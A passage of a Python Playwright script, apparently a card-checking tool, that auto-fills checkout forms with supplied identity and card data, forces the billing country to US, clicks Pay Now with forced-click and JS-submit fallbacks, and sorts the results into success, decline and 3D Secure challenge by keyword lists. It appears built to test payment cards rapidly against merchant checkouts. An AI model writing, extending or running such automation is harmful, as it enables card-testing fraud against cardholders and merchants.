    if (r.width < 2 || r.height < 2) return false;
    const st = window.getComputedStyle(el);
    return st.visibility !== 'hidden' && st.display !== 'none' && parseFloat(st.opacity || '1') > 0.05;
  };
  const setVal = (el, val) => {
    try {
      const d = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value');
      if (d && d.set) { d.set.call(el, val); } else { el.value = val; }
    } catch (e) { try { el.value = val; } catch (e2) {} }
    el.dispatchEvent(new Event('input', {bubbles: true}));
    el.dispatchEvent(new Event('change', {bubbles: true}));
    el.dispatchEvent(new Event('blur', {bubbles: true}));
    el.setAttribute('data-kf', '1');
  };
  const inputs = Array.from(document.querySelectorAll('input, textarea'));
  for (const el of inputs) {
    if (!visible(el)) continue;
    if (el.getAttribute('data-kf') === '1') continue;
    const t = (el.type || 'text').toLowerCase();
    if (['hidden','checkbox','radio','submit','button','file','image','password','search'].includes(t)) continue;
    const hay = [el.placeholder, el.name, el.id, el.getAttribute('aria-label'),
                 el.autocomplete, el.getAttribute('data-testid')].join(' ').toLowerCase();
    if (!hay.trim()) continue;
    if (/(card|cc-|cvc|cvv|security code|expir)/.test(hay)) continue;
    if (/(discount|coupon|promo|search|quantity)/.test(hay)) continue;
    let key = null;
    if (/e-?mail/.test(hay)) key = 'email';
    else if (/first name|given name/.test(hay)) key = 'first';
    else if (/last name|surname|family name/.test(hay)) key = 'last';
    else if (/full ?name|name on account|billing name|holder name/.test(hay)) key = 'full_name';
    else if (/address|street|line1|line 1/.test(hay)) key = 'street';
    else if (/city|town/.test(hay)) key = 'city';
    else if (/\\bstate\\b|province|region/.test(hay)) key = 'state';
    else if (/zip|postal|postcode|pincode/.test(hay)) key = 'postal';
    if (!key) continue;
    seen.add(key);
    const val = (p[key] || '').toString().trim();
    if (!val) continue;
    if (key === 'state' && el.tagName === 'SELECT') continue;
    setVal(el, val);
    res.filled.push(key);
  }
  res.found = Array.from(seen);
  return res;
}
"""


async def fast_fill_identity(page: Page, identity: Dict[str, str]) -> Dict[str, List[str]]:
    """One JS pass across all frames: fills the whole form instantly."""
    payload = {
        "email": identity.get("email", ""),
        "first": identity.get("first", ""),
        "last": identity.get("last", ""),
        "full_name": identity.get("full_name", ""),
        "street": identity.get("street", ""),
        "city": identity.get("city", ""),
        "state": identity.get("state", ""),
        "postal": identity.get("postal", ""),
    }
    filled: set = set()
    found: set = set()
    for frame in page.frames:
        try:
            got = await frame.evaluate(FAST_IDENTITY_JS, payload)
        except Exception:
            continue
        if not isinstance(got, dict):
            continue
        filled.update(got.get("filled") or [])
        found.update(got.get("found") or [])
    return {"filled": sorted(filled), "found": sorted(found)}


async def force_fill(
    page: Page,
    selectors: List[str],
    value: str,
    label: str,
    keywords: Optional[List[str]] = None,
    exclude: Tuple[str, ...] = (),
    retries: int = 3,
    type_chars: bool = False,
) -> bool:
    for attempt in range(retries):
        loc = await find_field(page, selectors, timeout=300)
        if loc:
            if (await loc.get_attribute("data-kf")) == "1":
                return True
            if await try_fill(loc, value, label, type_chars):
                return True
        if keywords:
            loc = await scan_by_keywords(page, keywords, exclude)
            if loc:
                if (await loc.get_attribute("data-kf")) == "1":
                    return True
                if await try_fill(loc, value, label, type_chars):
                    return True
        await asyncio.sleep(0.02 + 0.02 * attempt)
    log.warning("%s not filled", label)
    return False

# ---------------------------------------------------------------
# BILLING / MINIMAL FILLERS
# ---------------------------------------------------------------
async def _choose_country_option(page: Page, label: str) -> bool:
    for opt_sel in (
        f'[role="option"]:has-text("{label}")',
        f'li:has-text("{label}")',
        f'div[role="option"]:has-text("{label}")',
        f'text="{label}"',
    ):
        try:
            cands = page.locator(opt_sel)
            n = await cands.count()
        except Exception:
            continue
        for i in range(min(n, 4)):
            opt = cands.nth(i)
            try:
                if await opt.is_visible(timeout=250):
                    await opt.click()
                    return True
            except Exception:
                continue
    return False


async def set_country(page: Page, code: str) -> bool:
    label = COUNTRY_NAMES.get(code, code)
    select_sels = [
        'select[autocomplete="country"]',
        'select[name*="country" i]',
        'select[id*="country" i]',
        'select[aria-label*="country" i]',
    ]
    loc = await find_field(page, select_sels, 900)
    if loc:
        if await fill_select(loc, code, label):
            log.info("Country -> %s", label)
            return True

    # hidden native select behind a custom dropdown
    for frame in page.frames:
        for sel in select_sels:
            try:
                cand = frame.locator(sel).first
                if await cand.count() == 0:
                    continue
                if await fill_select(cand, code, label):
                    log.info("Country -> %s (hidden select)", label)
                    return True
            except Exception:
                continue

    combo = await find_field(
        page,
        [
            'button[aria-label*="country" i]',
            'button[role="combobox"][aria-label*="country" i]',
            '[role="combobox"]:has-text("Country")',
            'button[id*="country" i]',
        ],
        800,
    )
    if not combo:
        # last resort: first short-text combobox on the form
        try:
            boxes = page.locator('[role="combobox"]')
            n = await boxes.count()
            for i in range(min(n, 4)):
                cand = boxes.nth(i)
                try:
                    if not await cand.is_visible(timeout=300):
                        continue
                    txt = (await cand.inner_text()).strip()
                    if "\n" in txt or len(txt) > 40:
                        continue
                    if any(x in txt.lower() for x in ("state", "city", "month", "year")):
                        continue
                    combo = cand
                    break
                except Exception:
                    continue
        except Exception:
            pass

    if not combo:
        return False
    try:
        await combo.click(timeout=1200)
        await asyncio.sleep(0.04)
        try:
            await page.keyboard.type(label, delay=12)
        except Exception:
            pass
        await asyncio.sleep(0.02)
        if await _choose_country_option(page, label):
            log.info("Country combo -> %s", label)
            return True
        try:
            await page.keyboard.press("Escape")
        except Exception:
            pass
    except Exception:
        pass
    return False


COUNTRY_SELECT_SELECTORS = [
    'select[autocomplete="country"]',
    'select[name*="country" i]',
    'select[id*="country" i]',
    'select[aria-label*="country" i]',
]


def _p(progress, msg: str):
    if progress:
        try:
            progress(msg)
        except Exception:
            pass


async def _country_is_us(page: Page) -> bool:
    """Cheap check so repeat force_country_us() calls don't rescan the page."""
    if page.is_closed():
        return False
    for frame in page.frames:
        for sel in COUNTRY_SELECT_SELECTORS:
            try:
                loc = frame.locator(sel).first
                if await loc.count() == 0:
                    continue
                val = (await loc.input_value() or "").strip().upper()
                if val in ("US", "USA"):
                    return True
            except Exception:
                continue
    try:
        boxes = page.locator('[role="combobox"]')
        n = await boxes.count()
        for i in range(min(n, 6)):
            cand = boxes.nth(i)
            try:
                if not await cand.is_visible(timeout=60):
                    continue
                txt = " ".join((await cand.inner_text()).split()).lower()
                if "united states" in txt or txt in ("us", "usa"):
                    return True
            except Exception:
                continue
    except Exception:
        pass
    return False


async def force_country_us(page: Page, progress=None) -> bool:
    """Hard-lock billing country to US no matter what the checkout auto-selected."""
    if await _country_is_us(page):
        _p(progress, "Country verified: US")
        return True
    saw_country = False
    for frame in page.frames:
        for sel in COUNTRY_SELECT_SELECTORS:
            try:
                cands = frame.locator(sel)
                n = await cands.count()
            except Exception:
                continue
            for i in range(min(n, 3)):
                el = cands.nth(i)
                try:
                    tag = await el.evaluate("e => e.tagName.toLowerCase()")
                except Exception:
                    continue
                if tag != "select":
                    continue
                saw_country = True
                try:
                    cur = (await el.input_value() or "").strip().upper()
                    if cur in ("US", "USA"):
                        _p(progress, "Country verified: US")
                        return True
                    opts = await el.evaluate(
                        "el => Array.from(el.options || []).map(o => ({v: (o.value || '').toUpperCase(), t: (o.textContent || '').trim().toLowerCase()}))"
                    )
                    target = None
                    for o in opts:
                        if o["v"] in ("US", "USA") or o["t"] in ("united states", "united states of america", "usa", "us"):
                            target = o
                            break
                    if not target:
                        continue
                    try:
                        await el.select_option(value=target["v"] or "US")
                    except Exception:
                        try:
                            await el.select_option(label="United States")
                        except Exception:
                            await el.evaluate(
                                """el => {
                                    el.value = 'US';
                                    el.dispatchEvent(new Event('input', { bubbles: true }));
                                    el.dispatchEvent(new Event('change', { bubbles: true }));
                                }"""
                            )
                    log.info("Country forced to US (was %s)", cur or "empty")
                    _p(progress, f"Country forced to US (was {cur or 'empty'})")
                    return True
                except Exception:
                    continue

    try:
        boxes = page.locator('[role="combobox"], button[aria-label*="country" i], button[role="combobox"]')
        n = await boxes.count()
        for i in range(min(n, 6)):
            cand = boxes.nth(i)
            try:
                if not await cand.is_visible(timeout=250):
                    continue
                txt = (await cand.inner_text()).strip()
                low = txt.lower()
                if any(x in low for x in ("state", "city", "month", "year", "quantity")):
                    continue
                if "united states" in low or txt.strip().upper() in ("US", "USA"):
                    _p(progress, "Country verified: US")
                    return True
                saw_country = True
                await cand.click(timeout=1000)
                await asyncio.sleep(0.04)
                try:
                    await page.keyboard.type("United States", delay=10)
                except Exception:
                    pass
                await asyncio.sleep(0.05)
                if await _choose_country_option(page, "United States"):
                    log.info("Country combo forced to US (was %s)", txt[:30])
                    _p(progress, "Country forced to US")
                    return True
                try:
                    await page.keyboard.press("Escape")
                except Exception:
                    pass
            except Exception:
                continue
    except Exception:
        pass
    if saw_country:
        _p(progress, "Country: could not select US")
    return False


async def fill_state(page: Page, state_code: str):
    sel = await find_field(page, ['select[autocomplete="address-level1"]', 'select[name*="state" i]', 'select[id*="state" i]'], 700)
    if sel:
        label = US_STATE_NAMES.get(state_code.upper(), state_code)
        if await fill_select(sel, state_code, label):
            try:
                await sel.evaluate("el => el.setAttribute('data-kf','1')")
            except Exception:
                pass
            log.info("State select -> %s", label)
            return True
    await force_fill(
        page,
        ['input[name="state"]', 'input[autocomplete="address-level1"]', 'input[placeholder*="State" i]', 'input[name*="state" i]'],
        state_code,
        "State",
        keywords=["state", "province", "region"],
        exclude=("address", "country"),
        retries=3,
    )
    return True


async def fill_email(page: Page, identity: Dict[str, str]):
    await force_fill(
        page,
        [
            'input[name="email"]',
            'input[type="email"]',
            'input[autocomplete="email"]',
            'input[placeholder*="email" i]',
            'input[id*="email" i]',
        ],
        identity["email"],
        "Email",
        keywords=["email", "e-mail"],
        exclude=("name", "card"),
        retries=3,
    )


async def fill_fullname(page: Page, identity: Dict[str, str]):
    await force_fill(
        page,
        [
            'input[name="fullName"]',
            'input[autocomplete="name"]',
            'input[placeholder*="Full Name" i]',
            'input[placeholder*="Full name" i]',
            'input[name*="fullName" i]',
            'input[id*="fullName" i]',
        ],
        identity["full_name"],
        "Full name",
        keywords=["full name", "fullname", "name on account", "billing name"],
        exclude=("card", "email", "phone", "company", "zip", "postal", "city", "state", "address", "cvc", "cvv", "exp"),
        retries=4,
    )


async def fill_zip(page: Page, identity: Dict[str, str], retries: int = 3) -> bool:
    return await force_fill(
        page,
        [
            'input[name="zipCode"]',
            'input[placeholder="Zip Code"]',
            'input[autocomplete="postal-code"]',
            'input[placeholder*="Zip" i]',
            'input[placeholder*="Postal" i]',
            'input[name*="zip" i]',
            'input[name*="postal" i]',
        ],
        identity["postal"],
        "Zip",
        keywords=["zip", "postal", "postcode", "pincode"],
        exclude=("city", "email"),
        retries=retries,
    )


async def fill_identity_missing(page: Page, identity: Dict[str, str], keys):
    keys = set(keys)
    if "email" in keys:
        await fill_email(page, identity)
    if keys & {"full_name", "first", "last"}:
        await fill_fullname(page, identity)
    if "state" in keys:
        await fill_state(page, identity["state"])
    if keys & {"street", "city", "postal"}:
        await fill_full_address(page, identity, retries=2)


async def fill_minimal(page: Page, identity: Dict[str, str], progress=None):
    log.info("Filling MINIMAL layout (fast)")
    _p(progress, "Filling identity fields")
    await force_country_us(page, progress)
    first = await fast_fill_identity(page, identity)
    filled = set(first["filled"])
    found = set(first["found"])
    # only second pass if key fields still missing
    if not ({"email", "full_name", "first"} & filled) or "postal" not in filled:
        second = await fast_fill_identity(page, identity)
        filled |= set(second["filled"])
        found |= set(second["found"])
    missing = found - filled

    if "email" not in filled:
        await fill_email(page, identity)
    if not ({"full_name", "first"} & filled):
        await fill_fullname(page, identity)
    if missing:
        await fill_identity_missing(page, identity, missing)
    if "postal" not in filled:
        if not await fill_zip(page, identity, retries=1):
            if await find_field(page, ['input[autocomplete="address-line1"]', 'input[placeholder*="Address" i]', 'input[name*="address" i]'], 150):
                await fill_full_address(page, identity, retries=1)
    log.info("MINIMAL filled: %s", ", ".join(sorted(filled)) or "none")


async def fill_full_address(page: Page, identity: Dict[str, str], retries: int = 3):
    await force_fill(
        page,
        [
            'input[name="addressLine"]',
            'input[placeholder="Address Line"]',
            'input[autocomplete="address-line1"]',
            'input[placeholder*="Address" i]',
            'input[name*="address" i]',
            'input[id*="address" i]',
        ],
        identity["street"],
        "Address",
        keywords=["address", "street", "line1"],
        exclude=("email", "city", "state"),
        retries=retries,
    )
    await force_fill(
        page,
        ['input[name="city"]', 'input[placeholder="City"]', 'input[autocomplete="address-level2"]', 'input[name*="city" i]'],
        identity["city"],
        "City",
        keywords=["city", "town"],
        exclude=("address", "email"),
        retries=retries,
    )
    await fill_state(page, identity["state"])
    await fill_zip(page, identity, retries=retries)


async def fill_billing(page: Page, identity: Dict[str, str], progress=None):
    log.info("Filling TWO-STEP billing layout (fast)")
    _p(progress, "Filling billing details")
    await force_country_us(page, progress)
    first = await fast_fill_identity(page, identity)
    filled = set(first["filled"])
    found = set(first["found"])
    if not ({"full_name", "first", "email"} & filled):
        second = await fast_fill_identity(page, identity)
        filled |= set(second["filled"])
        found |= set(second["found"])
    missing = found - filled

    if not ({"full_name", "first"} & filled):
        await fill_fullname(page, identity)
    if "email" not in filled:
        await fill_email(page, identity)
    if missing:
        await fill_identity_missing(page, identity, missing)
    log.info("BILLING filled: %s", ", ".join(sorted(filled)) or "none")


# ---------------------------------------------------------------
# CARD
# ---------------------------------------------------------------
CARD_OPTION_RE = re.compile(
    r"^(card|cards|credit card|debit card|credit\s*/?\s*debit card|debit\s*/?\s*credit card|"
    r"card payment|pay with card|payment card|add card|add new card|new card|use card|"
    r"card \(credit\s*/?\s*debit\))$",
    re.I,
)


async def _click_card_option(page: Page) -> bool:
    """Click the 'Card' payment-method row/radio. Works with labels, roles and plain divs."""
    for frame in page.frames:
        try:
            matches = frame.get_by_text(CARD_OPTION_RE)
            n = await matches.count()
        except Exception:
            continue
        for i in range(min(n, 12)):
            el = matches.nth(i)
            try:
                if not await el.is_visible(timeout=100):
                    continue
                txt = " ".join((await el.inner_text()).split()).lower()
                if not CARD_OPTION_RE.match(txt):
                    continue
                box = await el.bounding_box()
                if not box or box["width"] < 30 or box["width"] > 520 or box["height"] > 140:
                    continue
                clicked = await el.evaluate(
                    """el => {
                        const target = el.closest('label, button, [role="radio"], [role="button"], [role="tab"], [role="option"], li') || el;
                        target.scrollIntoView({block: 'center'});
                        const radio = target.querySelector && target.querySelector('input[type="radio"]');
                        if (radio) radio.click();
                        target.click();
                        if (el !== target) el.click();
                        return true;
                    }"""
                )
                if clicked:
                    log.info("Clicked Card option (%s)", txt[:30])
                    return True
            except Exception:
                continue

    # fallback: any radio input/role whose nearby text mentions card
    for frame in page.frames:
        try:
            done = await frame.evaluate(
                """() => {
                    const radios = Array.from(document.querySelectorAll('input[type="radio"], [role="radio"]'));
                    for (const r of radios) {
                        if (r.offsetParent === null) continue;
                        const parent = r.closest('label') || r.parentElement || r;
                        const box = parent.getBoundingClientRect();
                        if (box.width < 20 || box.height < 10) continue;
                        const txt = (parent.innerText || r.getAttribute('aria-label') || '').toLowerCase();
                        if (/\\bcard\\b/.test(txt) && !/cash app|apple|google/.test(txt)) {
                            r.scrollIntoView({block: 'center'});
                            r.click();
                            parent.click && parent.click();
                            return true;
                        }
                    }
                    return false;
                }"""
            )
            if done:
                log.info("Clicked Card radio")
                return True
        except Exception:
            continue
    return False


async def ensure_card_method_selected(page: Page, progress=None, wait_s: float = 2.5) -> bool:
    if await find_field(page, CARD_NUMBER_SELECTORS, 250):
        return True
    if page.is_closed():
        return False
    if not await _click_card_option(page):
        return bool(await find_field(page, CARD_NUMBER_SELECTORS, 300))

    log.info("Selecting Card method")
    _p(progress, "Card payment method selected")
    deadline = time.time() + wait_s
    while time.time() < deadline:
        if page.is_closed():
            return False
        if await find_field(page, CARD_NUMBER_SELECTORS, 250):
            log.info("Card fields opened")
            return True
        await asyncio.sleep(0.04)

    # some checkouts need a second tap on the row after React re-renders
    await _click_card_option(page)
    return bool(await find_field(page, CARD_NUMBER_SELECTORS, 700))


async def fill_expiry(page: Page, month: str, year: str):
    yy = year[-2:]
    loc = await find_field(page, CARD_EXP_SELECTORS, 800)
    if loc:
        try:
            ml = str(await loc.get_attribute("maxlength") or "")
        except Exception:
            ml = ""
        if ml == "2":
            if await try_fill(loc, month, "Exp month", type_chars=True):
                yy_loc = await find_field(
                    page,
                    ['input[autocomplete="cc-exp-year"]', 'input[placeholder*="YY" i]', 'input[name*="expYear" i]'],
                    600,
                )
                if yy_loc:
                    await try_fill(yy_loc, yy, "Exp year", type_chars=True)
            return
        if await try_fill(loc, f"{month}{yy}", "Expiry", type_chars=True):
            return
        await try_fill(loc, f"{month}/{yy}", "Expiry", type_chars=True)
        return

    mm_loc = await find_field(
        page,
        ['input[autocomplete="cc-exp-month"]', 'input[placeholder="MM" i]', 'input[name*="expMonth" i]'],
        600,
    )
    yy_loc = await find_field(
        page,
        ['input[autocomplete="cc-exp-year"]', 'input[placeholder*="YY" i]', 'input[name*="expYear" i]'],
        600,
    )
    if mm_loc:
        await try_fill(mm_loc, month, "Exp month", type_chars=True)
    if yy_loc:
        await try_fill(yy_loc, yy, "Exp year", type_chars=True)


async def fill_cvc(page: Page, cvv: str):
    if await find_field(page, CARD_CVC_SELECTORS, 700):
        await force_fill(page, CARD_CVC_SELECTORS, cvv, "CVC", retries=3, type_chars=True)


async def fill_card_fields(page: Page, data: Dict[str, str], identity: Dict[str, str], progress=None) -> bool:
    card, month, year, cvv = data["card"], data["month"], data["year"], data["cvv"]
    if not await find_field(page, CARD_NUMBER_SELECTORS, 300):
        await ensure_card_method_selected(page, progress)

    card_loc = None
    for i in range(6):
        card_loc = await find_field(page, CARD_NUMBER_SELECTORS, 180)
        if card_loc:
            break
        if i % 2 == 0:
            await ensure_card_method_selected(page, progress)
        await asyncio.sleep(0.02)
    if not card_loc:
        return False

    filled = False
    for _ in range(3):
        if await try_fill(card_loc, card, "Card number", type_chars=True):
            filled = True
            break
        card_loc = await find_field(page, CARD_NUMBER_SELECTORS, 500) or card_loc
        await asyncio.sleep(0.02)
    if not filled:
        return False
    _p(progress, f"Card number filled: ****{card[-4:]}")

    await fill_expiry(page, month, year)
    _p(progress, f"Expiry filled: {month}/{year[-2:]}")
    await fill_cvc(page, cvv)
    _p(progress, "CVC filled")

    name_loc = await find_field(
        page,
        ['input[autocomplete="cc-name"]', 'input[name*="cardholder" i]', 'input[placeholder*="Name on card" i]'],
        300,
    )
    if name_loc:
        await try_fill(name_loc, identity.get("full_name", ""), "Cardholder")
    return True

# ---------------------------------------------------------------
# FLOW CONTROL
# ---------------------------------------------------------------
async def detect_mode(page: Page) -> str:
    if await find_field(page, CARD_NUMBER_SELECTORS, 500):
        return "minimal"
    if await find_field(
        page,
        [
            'text=/billing address/i',
            'text=/address line/i',
            'input[placeholder="Address Line"]',
            'input[autocomplete="address-line1"]',
        ],
        400,
    ):
        return "two_step"
    if await find_field(page, CONTINUE_SELECTORS, 300):
        return "two_step"
    return "minimal"


async def dismiss_overlays(page: Page):
    for sel in (
        'button:has-text("Accept all")',
        'button:has-text("Accept All")',
        'button:has-text("Accept")',
        'button:has-text("Got it")',
        'button:has-text("I agree")',
    ):
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=200):
                await loc.click(timeout=600)
                await asyncio.sleep(0.02)
        except Exception:
            pass


CONTINUE_TEXT_RE = re.compile(r"continue", re.I)


async def find_continue_button(page: Page) -> Optional[Locator]:
    """Bottom 'Continue to Payment' button, never wallet/guest variants."""
    best = None
    best_score = -1.0
    for frame in page.frames:
        try:
            els = frame.locator("button, [role='button'], a")
            n = await els.count()
        except Exception:
            continue
        for i in range(min(n, 120)):
            el = els.nth(i)
            try:
                if not await el.is_visible(timeout=80):
                    continue
                txt = " ".join((await el.inner_text()).split()).lower()
                if not txt or len(txt) > 45 or not CONTINUE_TEXT_RE.search(txt):
                    continue
                if any(x in txt for x in ("apple", "google", "shopping", "browsing", "guest", "without")):
                    continue
                box = await el.bounding_box()
                if not box or box["width"] < 60 or box["height"] < 20:
                    continue
                score = box["y"] + box["height"] + (box["width"] * box["height"]) / 100000.0
                if score > best_score:
                    best, best_score = el, score
            except Exception:
                continue
    if best is None:
        # custom div-based buttons that are not real button/a elements
        try:
            matches = page.get_by_text(re.compile(r"continue", re.I))
            n = await matches.count()
            for i in range(min(n, 25)):
                el = matches.nth(i)
                try:
                    if not await el.is_visible(timeout=80):
                        continue
                    txt = " ".join((await el.inner_text()).split()).lower()
                    if not txt or len(txt) > 45:
                        continue
                    if any(x in txt for x in ("apple", "google", "shopping", "browsing", "guest", "without")):
                        continue
                    box = await el.bounding_box()
                    if not box or box["width"] < 50 or box["height"] < 15:
                        continue
                    score = box["y"] + box["height"] + (box["width"] * box["height"]) / 100000.0
                    if score > best_score:
                        best, best_score = el, score
                except Exception:
                    continue
        except Exception:
            pass
    return best


PAYMENT_STEP_TEXT = [
    'text=/payment method/i',
    'text=/card number/i',
    'text=/card information/i',
    'text=/credit or debit card/i',
    'text=/debit or credit card/i',
]


async def wait_payment_step(page: Page, timeout_s: float = 2.2) -> bool:
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        if page.is_closed():
            return False
        if await find_field(page, CARD_NUMBER_SELECTORS, 250):
            return True
        if await find_field(page, PAYMENT_STEP_TEXT, 150):
            return True
        await asyncio.sleep(0.03)
    return False


async def click_continue(page: Page, progress=None) -> bool:
    original = page.url
    for attempt in range(3):
        btn = await find_continue_button(page)
        if not btn:
            if attempt == 0:
                _p(progress, "Continue button not found, waiting")
            await asyncio.sleep(0.03)
            continue

        try:
            disabled = await btn.is_disabled()
        except Exception:
            disabled = False
        if disabled:
            _p(progress, "Continue disabled, waiting for form validation")
            for _ in range(15):
                await asyncio.sleep(0.04)
                try:
                    if not await btn.is_disabled():
                        break
                except Exception:
                    break

        _p(progress, "Clicking Continue to Payment")
        if not await _click_element(btn):
            await asyncio.sleep(0.02)
            continue
        try:
            await page.wait_for_load_state("domcontentloaded", timeout=2000)
        except Exception:
            pass

        if await wait_payment_step(page, timeout_s=2.0):
            log.info("Continue opened payment step (attempt %s)", attempt + 1)
            return True
        if page.is_closed():
            return False
        if page.url != original:
            log.info("Continue navigated -> %s", page.url[:80])
            return True
        if not await find_continue_button(page):
            log.info("Continue button gone, assuming step advanced")
            return True
        log.info("continue click had no effect, attempt %s", attempt + 1)
        _p(progress, "Continue click no effect, retrying")
        await asyncio.sleep(0.03)

    # last resort: JS click the real Continue, else submit the form it lives in
    try:
        done = await page.evaluate(
            """() => {
                const els = Array.from(document.querySelectorAll('button, [role="button"], a'));
                const b = els.find(x => /continue/i.test(x.innerText || '') && !/apple|google|shop|guest|without/i.test(x.innerText || ''));
                if (b) { b.scrollIntoView({block: 'center'}); b.click(); return true; }
                const f = document.querySelector('form');
                if (f) { f.requestSubmit ? f.requestSubmit() : f.submit(); return true; }
                return false;
            }"""
        )
        if done:
            _p(progress, "Continue dispatched by JS")
            return True
    except Exception:
        pass
    _p(progress, "Could not click Continue")
    return False


PAY_TEXT_RE = re.compile(r"pay\s*now", re.I)


async def _click_element(el) -> bool:
    try:
        await el.scroll_into_view_if_needed(timeout=800)
    except Exception:
        pass
    try:
        await el.click(timeout=2000)
        return True
    except Exception:
        pass
    try:
        await el.click(force=True, timeout=1200)
        return True
    except Exception:
        pass
    try:
        await el.evaluate(
            """el => {
                const r = el.getBoundingClientRect();
                const o = {bubbles: true, cancelable: true, view: window,
                           clientX: r.left + r.width / 2, clientY: r.top + r.height / 2};
                el.dispatchEvent(new PointerEvent('pointerdown', o));
                el.dispatchEvent(new MouseEvent('mousedown', o));
                el.dispatchEvent(new PointerEvent('pointerup', o));
                el.dispatchEvent(new MouseEvent('mouseup', o));
                el.dispatchEvent(new MouseEvent('click', o));
            }"""
        )
        return True
    except Exception:
        return False


async def find_pay_button(page: Page) -> Optional[Locator]:
    """Bottom Pay Now button only - never the Apple/Google wallet buttons."""
    for sel in (
        'button:has-text("Pay now")',
        'button:has-text("Pay Now")',
        '[role="button"]:has-text("Pay now")',
        '[role="button"]:has-text("Pay Now")',
        'button[type="submit"]:has-text("Pay")',
    ):
        try:
            loc = page.locator(sel).first
            if await loc.count() and await loc.is_visible(timeout=120):
                txt = " ".join((await loc.inner_text()).split()).lower()
                if "apple" not in txt and "google" not in txt:
                    return loc
        except Exception:
            continue

    best = None
    best_score = -1.0
    for frame in page.frames:
        try:
            els = frame.locator("button, [role='button']")
            n = await els.count()
        except Exception:
            continue
        for i in range(min(n, 40)):
            el = els.nth(i)
            try:
                if not await el.is_visible(timeout=40):
                    continue
                txt = " ".join((await el.inner_text()).split()).lower()
                if not txt or len(txt) > 40 or not PAY_TEXT_RE.search(txt):
                    continue
                if "apple" in txt or "google" in txt:
                    continue
                box = await el.bounding_box()
                if not box or box["width"] < 60 or box["height"] < 20:
                    continue
                score = box["y"] + box["height"]
                if score > best_score:
                    best, best_score = el, score
            except Exception:
                continue
    return best


async def pay_button_visible(page: Page) -> bool:
    for sel in ('button:has-text("Pay Now")', 'button:has-text("Pay now")', '[role="button"]:has-text("Pay Now")'):
        try:
            loc = page.locator(sel).first
            if await loc.count() and await loc.is_visible(timeout=150):
                return True
        except Exception:
            continue
    return False


async def missing_required_fields(page: Page) -> List[str]:
    missing: List[str] = []
    checks = (
        ("email", ['input[type="email"]', 'input[autocomplete="email"]'], "text"),
        ("name", ['input[name="fullName"]', 'input[autocomplete="name"]', 'input[placeholder*="Full Name" i]'], "text"),
        ("card", CARD_NUMBER_SELECTORS, "card"),
        ("expiry", CARD_EXP_SELECTORS, "digits3"),
        ("cvc", CARD_CVC_SELECTORS, "digits3"),
        ("zip", ['input[name="zipCode"]', 'input[autocomplete="postal-code"]', 'input[placeholder*="Zip" i]'], "text"),
    )
    for label, sels, kind in checks:
        loc = await find_field(page, sels, 80)
        if not loc:
            continue
        try:
            val = await loc.input_value()
        except Exception:
            continue
        value = val or ""
        if kind == "card":
            if len(re.sub(r"\D", "", value)) < 12:
                missing.append("card")
        elif kind == "digits3":
            if len(re.sub(r"\D", "", value)) < 3:
                missing.append(label)
        elif not value.strip():
            missing.append(label)
    return missing


async def submit_payment(page: Page, progress=None) -> bool:
    original_url = page.url
    for attempt in range(3):
        btn = await find_pay_button(page)
        if not btn:
            _p(progress, "Pay Now not found, retrying")
            await asyncio.sleep(0.02)
            continue

        try:
            disabled = await btn.is_disabled()
        except Exception:
            disabled = False
        if disabled:
            for _ in range(4):
                await asyncio.sleep(0.04)
                try:
                    if not await btn.is_disabled():
                        disabled = False
                        break
                except Exception:
                    break
            if disabled:
                _p(progress, "Pay still disabled, force click")

        if disabled:
            missing = await missing_required_fields(page)
            if missing:
                _p(progress, "Still empty: " + ", ".join(missing))
                return False

        _p(progress, "Clicking Pay Now")
        clicked = await _click_element(btn)
        if not clicked:
            try:
                clicked = await page.evaluate(
                    """() => {
                        const els = Array.from(document.querySelectorAll('button, [role="button"]'));
                        const b = els.find(x => /pay\\s*now/i.test((x.innerText || '')) && !/apple|google/i.test(x.innerText || ''));
                        if (b) { b.click(); return true; }
                        return false;
                    }"""
                )
            except Exception:
                clicked = False
        if not clicked:
            await asyncio.sleep(0.02)
            continue

        try:
            await page.wait_for_load_state("domcontentloaded", timeout=1200)
        except Exception:
            pass
        if page.url != original_url:
            return True
        if not await pay_button_visible(page):
            return True
        log.info("pay click had no effect, attempt %s", attempt + 1)
        _p(progress, "Pay click no effect, retrying")
        await asyncio.sleep(0.02)

    try:
        await page.evaluate(
            """() => {
                const els = Array.from(document.querySelectorAll('button, [role="button"], a'));
                const b = els.find(x => /pay\\s*now/i.test(x.innerText || '') && !/apple|google/i.test(x.innerText || ''));
                if (b) { b.scrollIntoView({block: 'center'}); b.click(); return; }
                const f = document.querySelector('form');
                if (f) { f.requestSubmit ? f.requestSubmit() : f.submit(); }
            }"""
        )
        _p(progress, "Pay dispatched by JS")
        return True
    except Exception:
        return False





# ---------------------------------------------------------------
# OUTCOME
# ---------------------------------------------------------------
SUCCESS_WORDS = (
    "payment successful", "payment complete", "thank you for your", "order confirmed",
    "payment received", "successfully paid", "transaction successful", "payment approved",
    "order placed", "purchase complete", "payment has been processed",
    "your payment was successful", "payment confirmed", "thanks for your purchase",
    "your order is confirmed", "receipt",
)
DECLINE_WORDS = (
    "payment failed", "card was declined", "your card was declined", "do not honor",
    "insufficient funds", "invalid card", "expired card", "incorrect cvc", "incorrect cvv",
    "unable to process", "transaction failed", "payment error", "try another card",
    "card not supported", "something went wrong", "authentication failed", "status: failed",
    "declined by issuer", "not sufficient funds", "pick a different payment method",
)
THREEDS_WORDS = (
    "3d secure", "3ds", "3-d secure", "three-d secure", "threedsecure",
    "authentication required", "complete authentication", "complete verification",
    "one-time password", "enter the code", "enter the otp", "enter otp",
    "bank verification", "verify your identity", "verify your card",
    "additional authentication", "issuer authentication", "card authentication",
    "secure checkout", "secure code", "verified by visa", "mastercard securecode",
    "mastercard identity check", "authenticate your payment", "confirm this payment",
    "approve this payment", "use your banking app", "open your banking app",
    "push notification", "biometric", "fingerprint", "passkey",
    "challenge", "acs",
)
# URL / iframe host fragments that mean a bank ACS / 3DS challenge is up
THREEDS_URL_HINTS = (
    "3ds", "acs", "authenticate", "challenge", "securecode", "verifiedbyvisa",
    "mastercardsecure", "threedsecure", "three-d-secure", "3dsecure",
    "cardinalcommerce", "cardinalprocessed", "songbird", "stripe.com/3d",
    "stripe.com/auth", "paypal.com/auth", "adyen.com", "checkout.com/3ds",
    "braintree", "arcot", "rsa.com", "emv3ds", "methodurl", "creq",
    "pareq", "termurl", "bankid", "otp",
)


async def collect_text(page: Page, include_tiny_frames: bool = False) -> str:
    """Collect visible body text. For 3DS detection, tiny frames can be included."""
    chunks = []
    for frame in page.frames:
